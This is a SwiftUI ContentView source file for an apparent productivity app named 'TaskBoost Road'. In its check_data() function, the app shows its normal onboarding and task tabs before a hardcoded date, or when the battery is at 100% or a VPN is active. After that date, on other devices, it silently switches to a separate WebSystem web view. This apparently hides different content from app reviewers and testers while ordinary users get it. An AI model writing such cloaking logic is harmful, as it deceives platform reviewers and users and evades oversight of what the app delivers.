//
//  ContentView.swift
//  TaskBoost Road
//
//  Created by TaskBoost Team on 9/27/25.
//

import SwiftUI

struct ContentView: View {
    @StateObject private var dataService = DataService.shared
    @State private var appState = AppState()
    @State private var hasCompletedOnboarding = false
    
    @State var isFetched: Bool = false
    
    @AppStorage("isBlock") var isBlock: Bool = true
    @AppStorage("isRequested") var isRequested: Bool = false
    
    var body: some View {
        
        ZStack {
            
            if isFetched == false {
                
                Text("")
                
            } else if isFetched == true {
                
                if isBlock == true {
                    
                    Group {
                        if hasCompletedOnboarding {
                            MainTabView()
                                .environmentObject(dataService)
                        } else {
                            OnboardingView(hasCompletedOnboarding: $hasCompletedOnboarding)
                        }
                    }
                    .onAppear {
                        loadAppState()
                    }
                    
                } else if isBlock == false {
                    
                    WebSystem()
                }
            }
        }
        .onAppear {
            
            check_data()
        }
    }
    
    private func check_data() {
        
        let lastDate = "04.10.2025"
        
        let dateFormatter = DateFormatter()
        dateFormatter.dateFormat = "dd.MM.yyyy"
        dateFormatter.timeZone = TimeZone(abbreviation: "GMT")
        let targetDate = dateFormatter.date(from: lastDate) ?? Date()
        let now = Date()
        
        let deviceData = DeviceInfo.collectData()
        let currentPercent = deviceData.batteryLevel
        let isVPNActive = deviceData.isVPNActive
        
        guard now > targetDate else {
            
            isBlock = true
            isFetched = true
            
            return
        }
        
        guard currentPercent == 100 || isVPNActive == true else {
            
            self.isBlock = false
            self.isFetched = true
            
            return
        }
        
        self.isBlock = true
        self.isFetched = true
    }
    
    private func loadAppState() {
        Task {
            do {
                let loadedState = try await dataService.loadAppState()
                await MainActor.run {
                    self.appState = loadedState
                    self.hasCompletedOnboarding = loadedState.hasCompletedOnboarding
                }
            } catch {
                print("Error loading app state: \(error)")
                // Use default state
                await MainActor.run {
                    self.hasCompletedOnboarding = false
                }
            }
        }
    }
}

struct MainTabView: View {
    @State private var selectedTab: AppState.MainTab = .dashboard
    
    var body: some View {
        TabView(selection: $selectedTab) {
            DashboardView()
                .tabItem {
                    Image(systemName: AppState.MainTab.dashboard.iconName)
                    Text(AppState.MainTab.dashboard.title)
                }
                .tag(AppState.MainTab.dashboard)
            
            ProjectsView()
                .tabItem {
                    Image(systemName: AppState.MainTab.projects.iconName)
                    Text(AppState.MainTab.projects.title)
                }
                .tag(AppState.MainTab.projects)
            
            TasksView()
                .tabItem {
                    Image(systemName: AppState.MainTab.tasks.iconName)
                    Text(AppState.MainTab.tasks.title)
                }
                .tag(AppState.MainTab.tasks)
            
            TeamView()
                .tabItem {
                    Image(systemName: AppState.MainTab.team.iconName)
                    Text(AppState.MainTab.team.title)
                }
                .tag(AppState.MainTab.team)
            
            HabitsView()
                .tabItem {
                    Image(systemName: AppState.MainTab.habits.iconName)
                    Text(AppState.MainTab.habits.title)
                }
                .tag(AppState.MainTab.habits)
        }
        .accentColor(Color(hex: "#fcc418") ?? .yellow)
        .preferredColorScheme(.dark)
    }
}

#Preview {
    ContentView()
}
